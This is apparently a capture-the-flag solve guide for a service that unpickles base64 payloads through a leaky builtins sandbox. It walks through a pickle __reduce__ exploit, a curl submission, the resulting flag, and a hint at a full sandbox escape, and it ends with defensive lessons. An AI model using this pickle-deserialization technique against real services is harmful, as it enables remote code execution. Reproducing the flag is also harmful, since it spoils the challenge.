# 🧩 IAF Mission Briefing Service — Solve Guide

## 🔍 Challenge Overview

The application accepts base64-encoded Python pickle payloads and deserializes them using a custom sandbox.

Goal:
Trigger the system to print `ACCESS_GRANTED` and retrieve the flag.

---

## 🕵️ Reconnaissance

### Endpoints

- `/` → UI
- `/submit` → Payload submission
- `/debug` → Sandbox info
- `/hint` → Progressive hints

---

## ⚙️ Vulnerability Analysis

From source :contentReference[oaicite:0]{index=0}:

```python
if module == 'builtins':
    return getattr(builtins, name)

Issue:
Entire builtins module is allowed
Dangerous functions still accessible

🧠 Key Insight

Server checks:

if 'ACCESS_GRANTED' in output:
```

👉 So we just need to print this string.

🛠️ Exploit

```python
import pickle
import base64

class Exploit:
    def __reduce__(self):
        import builtins
        return (builtins.print, ("ACCESS_GRANTED",))

payload = base64.b64encode(pickle.dumps(Exploit())).decode()
print(payload)
```

🚀 Send Payload

```bash
curl -X POST http://localhost:8001/submit \
  -H "Content-Type: application/json" \
  -d '{"payload": "<BASE64_PAYLOAD>"}'
```

📊 Output
``` json
{
  "status": "ACCESS GRANTED",
  "flag": "flag{b4se-64_P!ckel_v3_3ploit_a9kq}"
}

```

🔓 Advanced Path (Optional)

Using:

marshal
types.FunctionType

Full sandbox escape possible.

🛡️ Lessons Learned
Pickle = code execution
Blacklist = weak defense
Builtins exposure = critical flaw

🏁 Conclusion
User-controlled pickle → Remote Code Execution